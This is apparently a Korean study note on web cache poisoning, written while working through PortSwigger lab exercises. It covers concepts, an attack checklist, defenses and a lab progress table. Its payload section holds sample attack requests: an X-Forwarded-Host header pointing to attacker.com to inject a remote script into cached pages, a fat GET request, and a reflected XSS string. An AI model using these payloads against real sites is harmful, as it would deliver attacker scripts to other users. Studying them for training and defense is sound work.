# 웹 캐시 포이즈닝

- 원문 주제: Web cache poisoning
- 공식 랩 목록: [LABS.md](../../LABS.md#web-cache-poisoning)

> 강의 내용을 옮기지 말고, 이해한 내용을 내 말로 정리하세요.
>
> 아래 내용은 직접 정리한 초안입니다. 랩을 풀면서 고치고 덧붙이세요.

## 핵심 개념

캐시는 **캐시 키**(보통 호스트+경로)가 같으면 저장된 응답을 그대로 돌려준다. 키에 포함되지 않는(unkeyed) 입력이 응답에 영향을 주면, 공격자가 그 입력으로 악성 응답을 만들어 **캐시에 심어** 다른 사용자에게 배달할 수 있다.

핵심은 "unkeyed 입력 중 응답에 반영되는 것"을 찾는 것이다. 대표적으로 `X-Forwarded-Host`, `X-Forwarded-Scheme` 같은 헤더, 키에서 빠진 쿼리 파라미터.

## 공격 흐름 / 체크리스트

1. 캐시 동작을 파악한다(응답의 `X-Cache: hit/miss`, `Age` 헤더).
2. unkeyed 입력을 찾는다(헤더, 쿠키, 특정 쿼리 파라미터). Burp Param Miner가 유용.
3. 그 입력이 응답에 반영되는지(reflected), 해로운 효과(XSS, 리다이렉트, 스크립트 출처 변경)를 내는지 본다.
4. 캐시되는 조건을 맞춰(확장자, 캐시 가능 경로) 악성 응답을 캐시에 심는다.
5. 피해자가 정상 URL로 받도록 재현한다.

## 자주 쓰는 페이로드

```text
# unkeyed 헤더로 스크립트 출처 오염
GET /?cb=123 HTTP/1.1
Host: VICTIM
X-Forwarded-Host: attacker.com
→ 응답 본문에 <script src="//attacker.com/..."> 로 반영되면 캐시에 저장

# fat GET (바디에 파라미터를 숨겨 키 회피)
GET /?param=x HTTP/1.1
...
param=<payload>

# 캐시 키에 없는 파라미터
/?utm_content="><script>alert(1)</script>
```

## 방어 방법

- 응답에 영향을 주는 입력은 **모두 캐시 키에 포함**하거나, 그런 입력을 응답에 반영하지 않는다.
- 신뢰하지 않는 헤더(`X-Forwarded-*`)를 애플리케이션 로직에 쓰지 않는다.
- 꼭 필요 없으면 캐싱을 끄거나, 정적 자원만 캐시한다.

## 랩 풀이

풀이 노트는 이 폴더에 [템플릿](../_TEMPLATE.md)을 복사해서 만들고, 아래 '노트' 칸에 링크하세요.

| 상태 | 난이도 | 랩 | 노트 |
|:---:|---|---|---|
| ⬜ | 🟡 중급 | [캐시 키에 없는 헤더를 이용한 웹 캐시 포이즈닝](https://portswigger.net/web-security/web-cache-poisoning/exploiting-design-flaws/lab-web-cache-poisoning-with-an-unkeyed-header) |[풀이](01-web-cache-poisoning-with-an-unkeyed-header.md) |
| ⬜ | 🟡 중급 | [캐시 키에 없는 쿠키를 이용한 웹 캐시 포이즈닝](https://portswigger.net/web-security/web-cache-poisoning/exploiting-design-flaws/lab-web-cache-poisoning-with-an-unkeyed-cookie) |[풀이](02-web-cache-poisoning-with-an-unkeyed-cookie.md) |
| ⬜ | 🟡 중급 | [여러 헤더를 이용한 웹 캐시 포이즈닝](https://portswigger.net/web-security/web-cache-poisoning/exploiting-design-flaws/lab-web-cache-poisoning-with-multiple-headers) |[풀이](03-web-cache-poisoning-with-multiple-headers.md) |
| ⬜ | 🟡 중급 | [알 수 없는 헤더를 이용한 표적 웹 캐시 포이즈닝](https://portswigger.net/web-security/web-cache-poisoning/exploiting-design-flaws/lab-web-cache-poisoning-targeted-using-an-unknown-header) |[풀이](04-web-cache-poisoning-targeted-using-an-unknown-header.md) |
| ⬜ | 🟡 중급 | [캐시 키에 없는 쿼리 문자열을 이용한 웹 캐시 포이즈닝](https://portswigger.net/web-security/web-cache-poisoning/exploiting-implementation-flaws/lab-web-cache-poisoning-unkeyed-query) |[풀이](05-web-cache-poisoning-unkeyed-query.md) |
| ⬜ | 🟡 중급 | [캐시 키에 없는 쿼리 파라미터를 이용한 웹 캐시 포이즈닝](https://portswigger.net/web-security/web-cache-poisoning/exploiting-implementation-flaws/lab-web-cache-poisoning-unkeyed-param) |[풀이](06-web-cache-poisoning-unkeyed-param.md) |
| ⬜ | 🟡 중급 | [파라미터 클로킹(cloaking)](https://portswigger.net/web-security/web-cache-poisoning/exploiting-implementation-flaws/lab-web-cache-poisoning-param-cloaking) |[풀이](07-web-cache-poisoning-param-cloaking.md) |
| ⬜ | 🟡 중급 | [fat GET 요청을 이용한 웹 캐시 포이즈닝](https://portswigger.net/web-security/web-cache-poisoning/exploiting-implementation-flaws/lab-web-cache-poisoning-fat-get) |[풀이](08-web-cache-poisoning-fat-get.md) |
| ⬜ | 🟡 중급 | [URL 정규화](https://portswigger.net/web-security/web-cache-poisoning/exploiting-implementation-flaws/lab-web-cache-poisoning-normalization) |[풀이](09-web-cache-poisoning-normalization.md) |
| ⬜ | 🔴 고급 | [캐시 조건이 엄격한 캐시에서 웹 캐시 포이즈닝으로 DOM 취약점 공격하기](https://portswigger.net/web-security/web-cache-poisoning/exploiting-design-flaws/lab-web-cache-poisoning-to-exploit-a-dom-vulnerability-via-a-cache-with-strict-cacheability-criteria) |[풀이](10-web-cache-poisoning-to-exploit-a-dom-vulnerability-via-a-cac.md) |
| ⬜ | 🔴 고급 | [여러 웹 캐시 포이즈닝 취약점 조합하기](https://portswigger.net/web-security/web-cache-poisoning/exploiting-design-flaws/lab-web-cache-poisoning-combining-vulnerabilities) |[풀이](11-web-cache-poisoning-combining-vulnerabilities.md) |
| ⬜ | 🔴 고급 | [캐시 키 인젝션](https://portswigger.net/web-security/web-cache-poisoning/exploiting-implementation-flaws/lab-web-cache-poisoning-cache-key-injection) |[풀이](12-web-cache-poisoning-cache-key-injection.md) |
| ⬜ | 🔴 고급 | [내부 캐시 포이즈닝](https://portswigger.net/web-security/web-cache-poisoning/exploiting-implementation-flaws/lab-web-cache-poisoning-internal) |[풀이](13-web-cache-poisoning-internal.md) |

## 참고

- [PortSwigger — Web cache poisoning](https://portswigger.net/web-security/web-cache-poisoning)
